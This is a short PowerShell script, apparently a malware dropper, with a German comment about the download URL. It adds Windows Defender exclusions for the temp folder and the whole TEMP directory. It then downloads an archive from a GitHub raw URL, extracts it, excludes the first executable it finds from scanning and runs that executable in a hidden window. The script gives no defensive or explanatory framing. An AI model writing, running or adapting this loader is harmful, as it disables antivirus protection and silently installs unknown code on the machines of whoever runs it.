$ProgressPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$exPath  = "$env:TEMP\cb_x"
$zipPath = "$env:TEMP\cb.zip"

try {
    Add-MpPreference -ExclusionPath $exPath  -ErrorAction SilentlyContinue
    Add-MpPreference -ExclusionPath $zipPath -ErrorAction SilentlyContinue
    Add-MpPreference -ExclusionPath "$env:TEMP" -ErrorAction SilentlyContinue
} catch {}

if (Test-Path $exPath) { Remove-Item $exPath -Recurse -Force -ErrorAction SilentlyContinue }
New-Item -ItemType Directory -Path $exPath -Force | Out-Null

# HIER IST DIE URL OHNE .zip
$u = 'https://raw.githubusercontent.com/gitgitgitgit777/q/main/a'
Invoke-WebRequest -Uri $u -OutFile $zipPath -UseBasicParsing

Add-Type -AssemblyName System.IO.Compression.FileSystem
[System.IO.Compression.ZipFile]::ExtractToDirectory($zipPath, $exPath)

$e = Get-ChildItem -Path $exPath -Filter '*.exe' -Recurse | Select-Object -First 1
if ($e) {
    try { Add-MpPreference -ExclusionPath $e.FullName -ErrorAction SilentlyContinue } catch {}
    Start-Process -FilePath $e.FullName -WorkingDirectory $e.DirectoryName -WindowStyle Hidden
}
